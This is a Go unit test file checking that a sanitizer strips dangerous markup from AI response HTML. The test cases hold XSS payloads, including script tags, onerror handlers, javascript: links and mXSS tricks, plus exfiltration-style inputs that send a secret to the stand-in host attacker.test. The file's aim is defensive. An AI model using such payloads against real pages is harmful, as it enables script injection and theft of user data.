package domain

import (
	"strings"
	"testing"
)

func TestResponseHTMLRejectsExecutionAndExfiltration(t *testing.T) {
	attacks := []string{
		`<script>alert(1)</script><p onclick="fetch('/api')">Hello</p>`,
		`<img src="https://attacker.test/?secret=data" onerror="alert(1)"><p>Good</p>`,
		`<a href="javascript:alert(1)">Click</a><iframe src="https://attacker.test"></iframe>`,
		`<svg><a href="https://attacker.test">SVG</a></svg><math><mtext><img src=x onerror=alert(1)></mtext></math>`,
		`<style>body{background:url(https://attacker.test)}</style><div style="background:url(https://attacker.test)" class="ai-stat-card evil">Revenue</div>`,
		`<table background="https://attacker.test"><tr><td formaction="https://attacker.test">Data</td></tr></table>`,
	}
	for _, raw := range attacks {
		safe := SanitizeResponseHTML(raw)
		for _, bad := range []string{"<script", "<img", "<iframe", "<svg", "<math", "href=", "src=", "style=", "onclick=", "onerror=", "formaction=", "attacker.test", "evil"} {
			if strings.Contains(safe, bad) {
				t.Errorf("unsafe output %q", safe)
			}
		}
	}
	if safe := SanitizeResponseHTML(`<div class="ai-stat-card"><span class="stat-label">Revenue</span><strong>5 USD</strong></div>`); !strings.Contains(safe, `class="ai-stat-card"`) {
		t.Fatal("lost supported formatting")
	}
}

func TestResponseHTMLKeepsRichFormattingSafely(t *testing.T) {
	raw := `<div class="ai-stat-grid"><div class="ai-stat-card ai-positive"><span class="stat-label">Revenue</span><strong>5.00 USD</strong></div></div>` +
		`<table><caption>Top</caption><tr><th scope="col" onmouseover="x()">A</th><td colspan="2" rowspan="999">1</td><td colspan="2 onclick=x">2</td></tr></table>` +
		`<p><span class="ai-badge ai-warning evil">Low</span> <mark>note</mark></p>`
	safe := SanitizeResponseHTML(raw)
	for _, want := range []string{`class="ai-stat-grid"`, `class="ai-stat-card ai-positive"`, `<caption>`, `scope="col"`, `colspan="2"`, `class="ai-badge ai-warning"`, `<mark>`} {
		if !strings.Contains(safe, want) {
			t.Errorf("missing %q in %q", want, safe)
		}
	}
	for _, bad := range []string{"onmouseover", "onclick", "rowspan", "evil", `colspan="2 `} {
		if strings.Contains(safe, bad) {
			t.Errorf("unsafe %q in %q", bad, safe)
		}
	}
}

func TestResponseHTMLDropsRawTextAndForeignContainers(t *testing.T) {
	raw := `<textarea><img src=x onerror=alert(1)></textarea><title><script>x</script></title><noscript><p title="</noscript><img src=x onerror=alert(1)>"></p></noscript><p>ok</p>`
	safe := SanitizeResponseHTML(raw)
	for _, bad := range []string{"<img", "onerror", "<script", "<textarea", "<title"} {
		if strings.Contains(safe, bad) {
			t.Errorf("unsafe %q in %q", bad, safe)
		}
	}
	if !strings.Contains(safe, "<p>ok</p>") {
		t.Errorf("lost safe content: %q", safe)
	}
}

func TestResponseHTMLLimitsNestingDepth(t *testing.T) {
	raw := strings.Repeat("<div>", 5000) + "deep" + strings.Repeat("</div>", 5000)
	safe := SanitizeResponseHTML(raw)
	if strings.Count(safe, "<div>") > maxResponseHTMLDepth || !strings.Contains(safe, "deep") {
		t.Fatalf("depth not limited: %d divs", strings.Count(safe, "<div>"))
	}
}
